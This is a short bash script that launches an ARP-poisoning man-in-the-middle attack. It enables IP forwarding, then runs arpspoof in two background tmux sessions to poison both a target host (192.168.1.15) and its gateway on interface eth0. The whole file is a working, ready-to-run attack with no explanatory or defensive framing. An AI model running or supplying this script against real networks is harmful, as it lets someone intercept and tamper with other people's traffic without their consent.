#!/usr/bin/env bash
set -e

IFACE="eth0"
GATEWAY="192.168.1.1"
TARGET="192.168.1.15"

echo "[*] Enabling IP forwarding..."
echo 1 > /proc/sys/net/ipv4/ip_forward

echo "[*] Starting ARP poisoning..."
tmux new-session -d -s arpspoof_target "arpspoof -i $IFACE -t $TARGET $GATEWAY"
tmux new-session -d -s arpspoof_gateway "arpspoof -i $IFACE -t $GATEWAY $TARGET"

echo "[+] ARP poisoning active."

